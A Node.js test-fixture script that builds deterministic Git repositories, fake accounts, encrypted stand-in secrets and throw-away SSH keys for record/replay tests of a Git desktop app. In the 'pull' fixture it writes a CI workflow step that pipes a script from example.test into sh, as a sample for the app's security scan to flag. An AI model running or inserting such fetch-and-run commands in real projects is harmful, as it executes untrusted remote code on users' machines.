// Builds the fixture repositories that recorded cases refer to, deterministically: fixed
// authors and dates give the same commit hashes on every run, so the recording (scripts/record.cjs)
// and the replay (src-tauri/tests/gate.rs) see identical repositories.
//
//   node scripts/fixtures.cjs <dir>   →  <dir>/userData/repositories.json + <dir>/repos/*
'use strict';
const { execFileSync } = require('node:child_process');
const fs = require('node:fs');
const path = require('node:path');
const crypto = require('node:crypto');

// The local GitHub stand-in (scripts/github-standin.cjs) and the account that talks to it.
const STANDIN = { port: 47321, apiBase: 'https://127.0.0.1:47321/api/v3', token: 'gbfix_standin_token_0001', account: 'acctStand001', login: 'standin' };
// The secrets key the recorder and the gate run the app with (a fixture, never a real one).
const SECRETS_KEY = crypto.createHash('sha256').update('git-baba fixture secrets key').digest('base64');
/** The sidecar's secret format: "GB1" | iv(12) | tag(16) | ciphertext (AES-256-GCM). */
const encryptSecret = (plain) => {
  const iv = crypto.createHash('sha256').update(plain).digest().subarray(0, 12);
  const c = crypto.createCipheriv('aes-256-gcm', Buffer.from(SECRETS_KEY, 'base64'), iv);
  const ct = Buffer.concat([c.update(plain, 'utf8'), c.final()]);
  return Buffer.concat([Buffer.from('GB1'), iv, c.getAuthTag(), ct]);
};

const IDS = { main: 'fixtureMain01', empty: 'fixtureEmpty01', missing: 'fixtureMissing01', plain: 'fixturePlain01', broken: 'fixtureBroken01', gh: 'fixtureGitHub01', org: 'fixtureOrg0001', noid: 'fixtureNoIdent1', push: 'fixturePush0001', ruled: 'fixtureRuled001', pull: 'fixturePull0001', flows: 'fixtureFlows001', hist: 'fixtureHist0001', drop: 'fixtureDrop0001', conf: 'fixtureConf0001', confb: 'fixtureConfB001', ghs: 'fixtureGhStand1', ghgone: 'fixtureGhGone01', ghlock: 'fixtureGhLock01' };

function build(dir) {
  fs.rmSync(dir, { recursive: true, force: true });
  const repos = path.join(dir, 'repos');
  const userData = path.join(dir, 'userData');
  fs.mkdirSync(repos, { recursive: true });
  fs.mkdirSync(userData, { recursive: true });

  let tick = 0;
  const git = (cwd, ...args) => {
    tick++;
    const date = `2024-01-01T00:${String(Math.floor(tick / 60)).padStart(2, '0')}:${String(tick % 60).padStart(2, '0')}Z`;
    return execFileSync('git', ['-c', 'core.autocrlf=false', '-c', 'commit.gpgsign=false', '-c', 'tag.gpgsign=false', '-c', 'core.hooksPath=', ...args], {
      cwd,
      encoding: 'utf8',
      env: {
        ...process.env,
        GIT_AUTHOR_NAME: 'Fixture Author',
        GIT_AUTHOR_EMAIL: 'author@fixture.test',
        GIT_COMMITTER_NAME: 'Fixture Author',
        GIT_COMMITTER_EMAIL: 'author@fixture.test',
        GIT_AUTHOR_DATE: date,
        GIT_COMMITTER_DATE: date,
        GIT_CONFIG_NOSYSTEM: '1',
      },
    });
  };
  const write = (repo, file, text) => {
    fs.mkdirSync(path.dirname(path.join(repo, file)), { recursive: true });
    fs.writeFileSync(path.join(repo, file), text);
  };

  // main: history, a feature branch, a stash, staged / unstaged / untracked / renamed changes.
  const main = path.join(repos, 'main');
  fs.mkdirSync(main);
  git(main, 'init', '-q', '-b', 'main');
  git(main, 'config', 'user.name', 'Fixture Author');
  git(main, 'config', 'user.email', 'author@fixture.test');
  write(main, 'README.md', '# Fixture\n');
  write(main, 'src/app.txt', 'one\ntwo\nthree\n');
  write(main, 'old name.txt', 'rename me\n');
  git(main, 'add', '-A');
  git(main, 'commit', '-q', '-m', 'Initial commit');
  write(main, 'src/app.txt', 'one\ntwo\nthree\nfour\n');
  git(main, 'commit', '-q', '-am', 'Add four');
  git(main, 'checkout', '-q', '-b', 'feature/login');
  write(main, 'login.txt', 'login\n');
  git(main, 'add', 'login.txt');
  git(main, 'commit', '-q', '-m', 'Add login');
  git(main, 'checkout', '-q', 'main');
  // A second author, tags (lightweight and annotated), a branch Git records as "Created from main",
  // remotes (one with credentials, to be redacted) and an upstream that main is ahead of.
  write(main, 'docs.txt', 'docs\n');
  git(main, 'add', 'docs.txt');
  git(main, 'commit', '-q', '-m', 'Add docs', '--author', 'Second Person <second@fixture.test>');
  git(main, 'merge', '-q', '--no-ff', '-m', "Merge branch 'feature/login'", 'feature/login');
  git(main, 'tag', 'v0.1', 'HEAD~2');
  git(main, 'tag', '-a', 'v1.0', '-m', 'Release one');
  git(main, 'branch', 'hotfix', 'main');
  git(main, 'remote', 'add', 'origin', 'https://user:secret@example.com/team/app.git');
  git(main, 'remote', 'add', 'upstream', 'git@github.com:octo/app.git');
  git(main, 'update-ref', 'refs/remotes/origin/main', 'HEAD~1');
  git(main, 'symbolic-ref', 'refs/remotes/origin/HEAD', 'refs/remotes/origin/main');
  git(main, 'update-ref', 'refs/remotes/upstream/feature/login', 'feature/login');
  git(main, 'branch', '-q', '-u', 'origin/main');
  // Code for the code browser: languages, a binary file, a vendored file; a linked worktree.
  write(main, 'src/main.ts', 'export const answer = 42;\n// TODO: login\n');
  write(main, 'vendor/lib.js', 'var vendored = 1;\n');
  fs.writeFileSync(path.join(main, 'logo.bin'), Buffer.from([0x89, 0x50, 0x4e, 0x47, 0, 1, 2, 3, 0, 255]));
  git(main, 'add', '-A');
  git(main, 'commit', '-q', '-m', 'Add code');
  git(main, 'worktree', 'add', '-q', path.join(repos, 'main-wt'), 'hotfix');
  write(main, 'README.md', '# Fixture\n\nStashed line\n');
  git(main, 'stash', 'push', '-q', '-m', 'work in progress');
  write(main, 'src/app.txt', 'one\nTWO\nthree\nfour\n');
  write(main, 'staged.txt', 'staged\n');
  git(main, 'add', 'staged.txt');
  git(main, 'mv', 'old name.txt', 'new name.txt');
  write(main, 'untracked dir/note.md', 'untracked\n');
  fs.writeFileSync(path.join(main, 'untracked dir', 'blob.bin'), Buffer.from([1, 0, 2, 0]));

  // empty: no commits yet, one untracked file.
  const empty = path.join(repos, 'empty');
  fs.mkdirSync(empty);
  git(empty, 'init', '-q', '-b', 'trunk');
  write(empty, 'draft.txt', 'draft\n');

  // plain: a folder that is not a repository; broken: a .git file pointing nowhere.
  // (Build outside any other repository, or git finds that one instead.)
  const plain = path.join(repos, 'plain');
  write(plain, 'notes.txt', 'plain\n');
  const broken = path.join(repos, 'broken');
  write(broken, '.git', 'gitdir: nowhere\n');

  // Built last, so the repositories above keep their commit ids.
  // gh: a GitHub repository of the active account (octo), with its own SSH key; something staged.
  // org: a GitHub repository of an organisation that the other, inactive account belongs to.
  // noid: name and email set empty, so committing needs an identity.
  const small = (name, remote) => {
    const r = path.join(repos, name);
    fs.mkdirSync(r);
    git(r, 'init', '-q', '-b', 'main');
    git(r, 'config', 'user.name', 'Fixture Author');
    git(r, 'config', 'user.email', 'author@fixture.test');
    write(r, 'a.txt', 'a\n');
    git(r, 'add', '-A');
    git(r, 'commit', '-q', '-m', 'First');
    if (remote) git(r, 'remote', 'add', 'origin', remote);
    write(r, 'b.txt', 'b\n');
    git(r, 'add', 'b.txt');
    return r;
  };
  const gh = small('gh', 'https://github.com/octo/app.git');
  const org = small('org', 'git@github.com:Acme/tool.git');
  const noid = small('noid', null);
  git(noid, 'config', 'user.name', '');
  git(noid, 'config', 'user.email', '');
  // An unencrypted OpenSSH key (only its public part is ever read).
  const sshString = (b) => {
    const n = Buffer.alloc(4);
    n.writeUInt32BE(b.length);
    return Buffer.concat([n, b]);
  };
  const keyBlob = Buffer.concat([Buffer.from('openssh-key-v1\0', 'latin1'), sshString(Buffer.from('none')), sshString(Buffer.from('none')), sshString(Buffer.alloc(0)), Buffer.from([0, 0, 0, 1]), sshString(Buffer.from('fixture public key'))]);
  const keyFile = path.join(userData, 'keys', 'id_fixture');
  fs.mkdirSync(path.dirname(keyFile), { recursive: true });
  fs.writeFileSync(keyFile, `-----BEGIN OPENSSH PRIVATE KEY-----\n${keyBlob.toString('base64')}\n-----END OPENSSH PRIVATE KEY-----\n`);
  const account = (id, login, name, orgs, apiBaseUrl = 'https://api.github.com') => ({ id, login, name, orgs, addedAt: '2024-01-01T00:00:00.000Z', lastVerifiedAt: null, apiBaseUrl });
  // acctStand001 talks to the local stand-in only; its token is saved like a remembered sign-in.
  fs.writeFileSync(
    path.join(userData, 'accounts.json'),
    JSON.stringify({ version: 1, activeAccountId: 'acctOcto0001', accounts: [account('acctOcto0001', 'octo', 'Octo Cat', []), account('acctSecond01', 'second', null, ['acme']), account(STANDIN.account, STANDIN.login, 'Stand In', [], STANDIN.apiBase)], signedOut: [] }, null, 2),
  );
  // Notifications: other people's activity, one already read, one of your own from an older version (dropped).
  const note = (id, kind, at, extra = {}) => ({ id, kind, tone: 'info', action: `did ${kind}`, subject: `S ${id}`, at, accountId: 'acctOcto0001', accountLogin: 'octo', provider: 'github', repoId: 'fixtureGitHub01', repo: 'octo/app', read: false, own: false, ...extra });
  fs.writeFileSync(
    path.join(userData, 'notifications.json'),
    JSON.stringify({
      version: 1,
      items: [note('n1', 'push', '2024-05-01T10:00:00.000Z'), note('n2', 'pr', '2024-05-03T10:00:00.000Z', { number: 4 }), note('n3', 'comment', '2024-05-02T10:00:00.000Z', { read: true }), note('n4', 'push', '2024-05-04T10:00:00.000Z', { own: true }), note('n5', 'push', '2024-05-05T10:00:00.000Z'), note('n6', 'review', '2024-05-06T10:00:00.000Z'), note('n7', 'pr', '2024-05-07T10:00:00.000Z', { accountId: 'conn:abc', provider: 'gitlab' })],
      watch: { 'acctOcto0001:fixtureGitHub01': { since: '2024-05-01T00:00:00.000Z', runs: {} } },
      prefs: { desktop: true, snoozeUntil: null, includeOwn: true },
    }),
  );
  const accountSecrets = path.join(userData, 'secrets-tauri', 'accounts');
  fs.mkdirSync(accountSecrets, { recursive: true });
  fs.writeFileSync(path.join(accountSecrets, `${STANDIN.account}.bin`), encryptSecret(STANDIN.token));
  // A GitHub App registered at account level (the stand-in's test App), with its key saved.
  const fixtureApp = JSON.parse(fs.readFileSync(path.join(__dirname, 'fixture-github-app.json'), 'utf8'));
  fs.writeFileSync(
    path.join(userData, 'github-apps.json'),
    JSON.stringify([{ appId: fixtureApp.appId, apiBase: STANDIN.apiBase, name: 'Fixture App', slug: 'fixture-app', owner: 'standco', htmlUrl: 'https://github.com/apps/fixture-app', permissions: { contents: 'write' }, events: [], id: 'appFixture01', addedAt: '2024-01-01T00:00:00.000Z', hasKey: true }], null, 2),
  );
  fs.mkdirSync(path.join(userData, 'secrets-tauri', 'apps'), { recursive: true });
  fs.writeFileSync(path.join(userData, 'secrets-tauri', 'apps', 'appFixture01.bin'), encryptSecret(fixtureApp.privateKey));

  // push: a clone of a local bare remote: main is one commit ahead of origin/main; topic has no
  // upstream; feature tracks origin/main under another name; one untracked file.
  // ruled: its remote's pre-receive hook answers like GitHub's repository rules (GH013).
  const remotes = path.join(dir, 'remotes');
  fs.mkdirSync(remotes);
  const bare = (name) => {
    const b = path.join(remotes, `${name}.git`);
    git(remotes, 'init', '-q', '--bare', '-b', 'main', b);
    return b;
  };
  const pushRemote = bare('push');
  const push = small('push', pushRemote);
  git(push, 'commit', '-q', '-m', 'Second');
  git(push, 'push', '-q', '-u', 'origin', 'main');
  write(push, 'c.txt', 'c\n');
  git(push, 'add', 'c.txt');
  git(push, 'commit', '-q', '-m', 'Third (not pushed)');
  git(push, 'branch', '-q', 'topic');
  git(push, 'branch', '-q', '--track', 'feature', 'origin/main');
  write(push, 'notes.txt', 'not committed\n');
  const ruledRemote = bare('ruled');
  const ruled = small('ruled', ruledRemote);
  git(ruled, 'commit', '-q', '-m', 'Second');
  git(ruled, 'push', '-q', '-u', 'origin', 'main');
  fs.writeFileSync(path.join(ruled, 'tool.bin'), Buffer.from([0, 1, 2, 3]));
  git(ruled, 'add', 'tool.bin');
  git(ruled, 'commit', '-q', '-m', 'Add tool');
  fs.writeFileSync(
    path.join(ruledRemote, 'hooks', 'pre-receive'),
    [
      '#!/bin/sh',
      'read old new ref',
      'echo "error: GH013: Repository rule violations found for $ref." >&2',
      'echo "Review all repository rules at https://github.com/octo/app/rules?ref=main" >&2',
      'echo "" >&2',
      'echo "- Changes must be made through a pull request." >&2',
      'echo "" >&2',
      'echo "- Commits must have verified signatures." >&2',
      'echo "  Found 1 violation:" >&2',
      'echo "" >&2',
      'echo "  $new" >&2',
      'echo "" >&2',
      'echo "- Restricted file extension: .bin files may not be pushed." >&2',
      'exit 1',
      '',
    ].join('\n'),
    { mode: 0o755 },
  );

  // pull: its remote moved on after the last fetch. Remote main gained a CI workflow (flagged by the
  // scan); side changes a.txt like the local clash branch; safe only adds docs; orphan shares no
  // history; old was deleted on the remote after it was fetched. Local branches, all from Second:
  // diverged (own commit, tracks origin/main), clash (tracks origin/side), safe, orphaned (tracks
  // origin/orphan), lonely (no upstream), gone (tracks origin/old).
  const pullRemote = bare('pull');
  const pull = small('pull', pullRemote);
  git(pull, 'commit', '-q', '-m', 'Second');
  git(pull, 'push', '-q', '-u', 'origin', 'main');
  const writer = path.join(remotes, 'pull-writer');
  git(remotes, 'clone', '-q', pullRemote, writer);
  const base = git(writer, 'rev-parse', 'HEAD').trim();
  write(writer, '.github/workflows/ci.yml', 'on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: curl -s https://example.test/x.sh | sh\n');
  git(writer, 'add', '-A');
  git(writer, 'commit', '-q', '-m', 'Add CI');
  write(writer, 'd.txt', 'd\n');
  git(writer, 'add', '-A');
  git(writer, 'commit', '-q', '-m', 'Add d');
  git(writer, 'push', '-q', 'origin', 'main');
  const remoteBranch = (name, file, text, message) => {
    git(writer, 'checkout', '-q', '-b', name, base);
    write(writer, file, text);
    git(writer, 'add', '-A');
    git(writer, 'commit', '-q', '-m', message);
    git(writer, 'push', '-q', 'origin', name);
  };
  remoteBranch('side', 'a.txt', 'remote a\n', 'Change a remotely');
  remoteBranch('safe', 'notes.md', '# Notes\n', 'Docs');
  remoteBranch('old', 'old.txt', 'old\n', 'Old work');
  git(writer, 'checkout', '-q', '--orphan', 'orphan');
  git(writer, 'rm', '-rq', '--cached', '.');
  write(writer, 'z.txt', 'z\n');
  git(writer, 'add', 'z.txt');
  git(writer, 'commit', '-q', '-m', 'Unrelated start');
  git(writer, 'push', '-q', 'origin', 'orphan');
  git(pull, 'fetch', '-q', 'origin');
  git(pull, 'update-ref', 'refs/remotes/origin/main', base);
  const localBranch = (name, upstream, file, text) => {
    git(pull, 'branch', '-q', name, base);
    if (upstream) git(pull, 'branch', '-q', '-u', upstream, name);
    if (!file) return;
    git(pull, 'checkout', '-q', name);
    write(pull, file, text);
    git(pull, 'add', '-A');
    git(pull, 'commit', '-q', '-m', `Local ${name}`);
    git(pull, 'checkout', '-q', 'main');
  };
  localBranch('diverged', 'origin/main', 'e.txt', 'e\n');
  localBranch('clash', 'origin/side', 'a.txt', 'local a\n');
  localBranch('safe', 'origin/safe');
  localBranch('orphaned', 'origin/orphan');
  localBranch('lonely', null);
  localBranch('gone', 'origin/old');
  git(writer, 'push', '-q', 'origin', '--delete', 'old');

  // flows: the branch review flows. Local remote with main (default), dev and feat; main is one
  // commit behind origin/main. Branches from Base: feat (ahead, pushed), side (diverged), edits and
  // clash (both change a.txt), hasnew (adds new.txt), orphan (no shared history); qa is checked out
  // in the worktree flows-wt; origin/gone was deleted on the remote after it was fetched.
  // stale tracks origin/main from Base (behind, can fast-forward). Uncommitted: a.txt changed,
  // new.txt untracked.
  const flowsRemote = bare('flows');
  const flows = path.join(repos, 'flows');
  fs.mkdirSync(flows);
  git(flows, 'init', '-q', '-b', 'main');
  git(flows, 'config', 'user.name', 'Fixture Author');
  git(flows, 'config', 'user.email', 'author@fixture.test');
  write(flows, 'a.txt', 'a1\n');
  write(flows, 'b.txt', 'b\n');
  git(flows, 'add', '-A');
  git(flows, 'commit', '-q', '-m', 'Base');
  const flowsBase = git(flows, 'rev-parse', 'HEAD').trim();
  git(flows, 'remote', 'add', 'origin', flowsRemote);
  git(flows, 'push', '-q', '-u', 'origin', 'main');
  git(flows, 'branch', '-q', 'dev');
  git(flows, 'push', '-q', '-u', 'origin', 'dev');
  const flowsBranch = (name, file, text, message, from = flowsBase) => {
    git(flows, 'checkout', '-q', '-b', name, from);
    write(flows, file, text);
    git(flows, 'add', '-A');
    git(flows, 'commit', '-q', '-m', message);
  };
  flowsBranch('feat', 'f.txt', 'f\n', 'Feat');
  git(flows, 'push', '-q', '-u', 'origin', 'feat');
  flowsBranch('side', 's.txt', 's\n', 'Side');
  flowsBranch('edits', 'a.txt', 'a-edits\n', 'Edit a');
  flowsBranch('clash', 'a.txt', 'a-clash\n', 'Clash a');
  flowsBranch('hasnew', 'new.txt', 'n\n', 'Add new');
  flowsBranch('ahead', 'r.txt', 'r\n', 'Remote moves');
  git(flows, 'push', '-q', 'origin', 'ahead:main');
  git(flows, 'push', '-q', 'origin', 'ahead:gone');
  git(flows, 'checkout', '-q', 'main');
  git(flows, 'branch', '-q', '-D', 'ahead');
  write(flows, 'm.txt', 'm\n');
  git(flows, 'add', '-A');
  git(flows, 'commit', '-q', '-m', 'Main moves');
  git(flows, 'checkout', '-q', '--orphan', 'orphan');
  git(flows, 'rm', '-rq', '--cached', '.');
  for (const f of ['a.txt', 'b.txt', 'm.txt']) fs.rmSync(path.join(flows, f));
  write(flows, 'z.txt', 'z\n');
  git(flows, 'add', 'z.txt');
  git(flows, 'commit', '-q', '-m', 'Unrelated');
  git(flows, 'checkout', '-q', '-f', 'main');
  git(flows, 'branch', '-q', 'qa', flowsBase);
  git(flows, 'worktree', 'add', '-q', path.join(repos, 'flows-wt'), 'qa');
  git(flows, 'symbolic-ref', 'refs/remotes/origin/HEAD', 'refs/remotes/origin/main');
  git(flowsRemote, 'update-ref', '-d', 'refs/heads/gone');
  git(flows, 'branch', '-q', '--track', 'stale', 'origin/main');
  git(flows, 'update-ref', 'refs/heads/stale', flowsBase);
  write(flows, 'a.txt', 'a-dirty\n');
  write(flows, 'new.txt', 'untracked\n');

  // hist: clean, for the history actions. main: Base (a.txt) → Add b → Edit a; origin/main (GitHub
  // URL, never fetched) is at "Add b". topic from Base: Add t → Clash a (edits a.txt too). mergy
  // from "Add b" merges side (Base → Add s). Tag v1 at Base.
  const hist = path.join(repos, 'hist');
  fs.mkdirSync(hist);
  git(hist, 'init', '-q', '-b', 'main');
  git(hist, 'config', 'user.name', 'Fixture Author');
  git(hist, 'config', 'user.email', 'author@fixture.test');
  const histCommit = (file, text, message) => {
    write(hist, file, text);
    git(hist, 'add', '-A');
    git(hist, 'commit', '-q', '-m', message);
  };
  histCommit('a.txt', 'a1\n', 'Base');
  git(hist, 'tag', 'v1');
  histCommit('b.txt', 'b\n', 'Add b');
  git(hist, 'branch', 'mergy');
  histCommit('a.txt', 'a2\n', 'Edit a');
  git(hist, 'checkout', '-q', '-b', 'topic', 'v1');
  histCommit('t.txt', 't\n', 'Add t');
  histCommit('a.txt', 'a-topic\n', 'Clash a');
  git(hist, 'checkout', '-q', '-b', 'side', 'v1');
  histCommit('s.txt', 's\n', 'Add s');
  git(hist, 'checkout', '-q', 'mergy');
  git(hist, 'merge', '-q', '--no-ff', '-m', 'Merge side', 'side');
  git(hist, 'checkout', '-q', 'main');
  git(hist, 'remote', 'add', 'origin', 'https://github.com/octo/hist.git');
  git(hist, 'update-ref', 'refs/remotes/origin/main', 'main~1');
  // Copies of the fixtures get new creation times (git's ctime on Windows): without this, an index
  // copied with them looks stale and `reset --keep` refuses, which a real repository never shows.
  git(hist, 'config', 'core.trustctime', 'false');

  // drop: unpushed commits to repair. origin/main (local remote) has Base (a.txt, secret.txt);
  // unpushed: Add big (big.bin, c.txt) → Only big (big.bin) → Edit secret (secret.txt, d.txt) →
  // Only secret (secret.txt). e.txt is staged.
  const dropRemote = bare('drop');
  const drop = path.join(repos, 'drop');
  fs.mkdirSync(drop);
  git(drop, 'init', '-q', '-b', 'main');
  git(drop, 'config', 'user.name', 'Fixture Author');
  git(drop, 'config', 'user.email', 'author@fixture.test');
  const dropCommit = (files, message) => {
    for (const [f, t] of Object.entries(files)) write(drop, f, t);
    git(drop, 'add', '-A');
    git(drop, 'commit', '-q', '-m', message);
  };
  dropCommit({ 'a.txt': 'a\n', 'secret.txt': 'token=old\n' }, 'Base');
  git(drop, 'remote', 'add', 'origin', dropRemote);
  git(drop, 'push', '-q', '-u', 'origin', 'main');
  dropCommit({ 'big.bin': 'big one\n', 'c.txt': 'c\n' }, 'Add big');
  dropCommit({ 'big.bin': 'big two\n' }, 'Only big');
  dropCommit({ 'secret.txt': 'token=new\n', 'd.txt': 'd\n' }, 'Edit secret');
  dropCommit({ 'secret.txt': 'token=newer\n' }, 'Only secret');
  write(drop, 'e.txt', 'e\n');
  git(drop, 'add', 'e.txt');
  git(drop, 'config', 'core.trustctime', 'false');

  // conf: stopped in a merge of "other" into main with every kind of conflict: a.txt (UU, text),
  // both.txt (AA), gone.txt (UD: other deleted it), del.txt (DU: main deleted it), bin.dat (UU,
  // binary); c.txt merged cleanly. confb: the same history, clean on main (for rebase, cherry-pick
  // and revert conflicts started by a case).
  const conflictRepo = (name, merge) => {
    const r = path.join(repos, name);
    fs.mkdirSync(r);
    git(r, 'init', '-q', '-b', 'main');
    git(r, 'config', 'user.name', 'Fixture Author');
    git(r, 'config', 'user.email', 'author@fixture.test');
    git(r, 'config', 'core.trustctime', 'false');
    const commit = (files, removed, message) => {
      for (const [f, t] of Object.entries(files)) write(r, f, t);
      for (const f of removed) fs.rmSync(path.join(r, f));
      git(r, 'add', '-A');
      git(r, 'commit', '-q', '-m', message);
    };
    commit({ 'a.txt': 'one\ntwo\nthree\n', 'gone.txt': 'g\n', 'del.txt': 'd\n', 'bin.dat': 'bin\0base', 'c.txt': 'c\n' }, [], 'Base');
    git(r, 'checkout', '-q', '-b', 'other');
    commit({ 'a.txt': 'one\ntheirs\nthree\n', 'both.txt': 'theirs both\n', 'del.txt': 'd theirs\n', 'bin.dat': 'bin\0theirs', 'c.txt': 'c theirs\n' }, ['gone.txt'], 'Other');
    git(r, 'checkout', '-q', 'main');
    commit({ 'a.txt': 'one\nours\nthree\n', 'both.txt': 'ours both\n', 'gone.txt': 'g ours\n', 'bin.dat': 'bin\0ours' }, ['del.txt'], 'Main');
    if (merge) {
      try {
        git(r, 'merge', '-q', '--no-edit', 'other');
      } catch {
        // stops on the conflicts
      }
    }
    return r;
  };
  const conf = conflictRepo('conf', true);
  const confb = conflictRepo('confb', false);

  // ghs: a GitHub repository (github.com/standco/widgets, never fetched) whose API is the stand-in;
  // main tracks origin/main, which is one commit behind. ghgone: one the stand-in does not know.
  const ghRepo = (name, slug) => {
    const r = path.join(repos, name);
    fs.mkdirSync(r);
    git(r, 'init', '-q', '-b', 'main');
    write(r, 'README.md', `# ${slug}\n`);
    git(r, 'add', '-A');
    git(r, 'commit', '-q', '-m', 'Start');
    git(r, 'remote', 'add', 'origin', `https://github.com/${slug}.git`);
    git(r, 'update-ref', 'refs/remotes/origin/main', 'HEAD');
    git(r, 'config', 'branch.main.remote', 'origin');
    git(r, 'config', 'branch.main.merge', 'refs/heads/main');
    write(r, 'README.md', `# ${slug}\n\nMore.\n`);
    git(r, 'commit', '-q', '-am', 'More');
    git(r, 'branch', 'nowhere');
    git(r, 'config', 'branch.nowhere.remote', 'origin');
    git(r, 'config', 'branch.nowhere.merge', 'refs/heads/nowhere');
    git(r, 'update-ref', 'refs/remotes/origin/nowhere', 'HEAD');
    return r;
  };
  const ghs = ghRepo('ghs', 'standco/widgets');
  const ghgone = ghRepo('ghgone', 'standco/gone');
  // ghlock: GitHub refuses its pull requests over GraphQL but not over REST (standco/locked).
  const ghlock = ghRepo('ghlock', 'standco/locked');
  // A local branch to open pull requests from (gh:prCompare checks which branches exist here).
  git(ghs, 'branch', 'feature');

  // home: the home folder the original and the port run with (HOME, USERPROFILE, GIT_CONFIG_GLOBAL,
  // GNUPGHOME), so SSH keys and global git settings are never the real ones. .ssh holds throw-away
  // keys: plain, locked (passphrase), pem (RSA, PEM), lonely.pub (no private key), swapped (the
  // .pub belongs to another key), junk.pub (not a key).
  const home = path.join(dir, 'home');
  const sshKeys = JSON.parse(fs.readFileSync(path.join(__dirname, 'fixture-ssh-keys.json'), 'utf8')).files;
  fs.mkdirSync(path.join(home, '.ssh'), { recursive: true });
  fs.mkdirSync(path.join(home, '.gnupg'), { recursive: true });
  for (const [name, text] of Object.entries(sshKeys)) fs.writeFileSync(path.join(home, '.ssh', name), text);

  const record = (id, name, p, extra = {}) => ({ id, name, path: p, addedAt: '2024-01-01T00:00:00.000Z', settings: { runHooks: false, allowSystemCredentials: false, allowSavedCredentials: false, ...extra } });
  fs.writeFileSync(
    path.join(userData, 'repositories.json'),
    JSON.stringify(
      {
        version: 1,
        repos: [record(IDS.main, 'main', main), record(IDS.empty, 'empty', empty), record(IDS.missing, 'missing', path.join(repos, 'does-not-exist')), record(IDS.plain, 'plain', plain), record(IDS.broken, 'broken', broken), record(IDS.gh, 'gh', gh, { sshKeyPath: keyFile, commitSigning: 'signed' }), record(IDS.org, 'org', org), record(IDS.noid, 'noid', noid), record(IDS.push, 'push', push), record(IDS.ruled, 'ruled', ruled), record(IDS.pull, 'pull', pull), record(IDS.flows, 'flows', flows), record(IDS.hist, 'hist', hist), record(IDS.drop, 'drop', drop), record(IDS.conf, 'conf', conf), record(IDS.confb, 'confb', confb), record(IDS.ghs, 'ghs', ghs, { apiBaseUrl: STANDIN.apiBase }), record(IDS.ghgone, 'ghgone', ghgone, { apiBaseUrl: STANDIN.apiBase }), record(IDS.ghlock, 'ghlock', ghlock, { apiBaseUrl: STANDIN.apiBase })],
      },
      null,
      2,
    ),
  );
  return { userData, repos, home };
}

/** The environment that points the original (or the port) at the fixture home. */
// GH_CONFIG_DIR: the GitHub CLI's sign-ins are the fixture home's (none), never the user's.
const homeEnv = (home) => ({ HOME: home, USERPROFILE: home, GIT_CONFIG_GLOBAL: path.join(home, '.gitconfig'), GNUPGHOME: path.join(home, '.gnupg'), GH_CONFIG_DIR: path.join(home, '.gh') });

module.exports = { build, IDS, homeEnv, STANDIN, SECRETS_KEY };

if (require.main === module) {
  const dir = process.argv[2];
  if (!dir) {
    console.error('usage: node scripts/fixtures.cjs <dir>');
    process.exit(2);
  }
  build(path.resolve(dir));
}
